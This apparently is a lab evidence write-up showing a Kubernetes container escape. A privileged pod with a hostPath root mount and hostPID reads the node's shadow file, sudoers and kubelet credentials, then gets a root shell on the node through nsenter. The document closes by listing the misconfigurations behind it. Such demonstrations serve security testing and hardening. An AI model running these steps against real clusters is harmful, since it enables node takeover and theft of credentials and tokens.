# Evidence: the attack works

Cluster: single-node AKS lab cluster, no Pod Security enforcement on the `attack-lab` namespace.

```
$ kubectl apply -f evil-pod-hostpath.yaml
pod/evil-pod-hostpath created

$ kubectl wait --for=condition=Ready pod/evil-pod-hostpath -n attack-lab --timeout=90s
pod/evil-pod-hostpath condition met
```

## Node filesystem is readable from inside the container

```
$ kubectl exec -n attack-lab evil-pod-hostpath -- ls /host/etc
...
hosts
hostname
krb5.conf
kubernetes
passwd
shadow
ssh
sudoers
...
```

The full node `/etc` is readable, including `shadow`, `sudoers` and `ssh`, through the `hostPath: /` mount.

## Kubelet credentials are readable

```
$ kubectl exec -n attack-lab evil-pod-hostpath -- ls /host/var/lib/kubelet
bootstrap-kubeconfig
kubeconfig
pki
pods
...
```

`kubeconfig` and `pki` are the kubelet's own credentials to the API server. `pods` holds the projected service account tokens of every other pod scheduled on this node.

## Root shell on the node

```
$ kubectl exec -n attack-lab evil-pod-hostpath -- nsenter -t 1 -m -u -i -n -p -- sh -c 'hostname; id'
aks-agentpool-83958569-vmss000000
uid=0(root) gid=0(root) groups=0(root)
```

`nsenter -t 1` joins the mount, UTS, IPC, network and PID namespaces of PID 1 on the node (available because the pod sets `hostPID: true` and is `privileged: true`). The result is a root shell on the node itself, not just in the container.

## What made this possible

- `securityContext.privileged: true`
- `hostPath` volume mounting `/` from the node
- `hostPID: true`

Any one of the first two is enough to reach the node filesystem. All three together give a full root shell on the node.
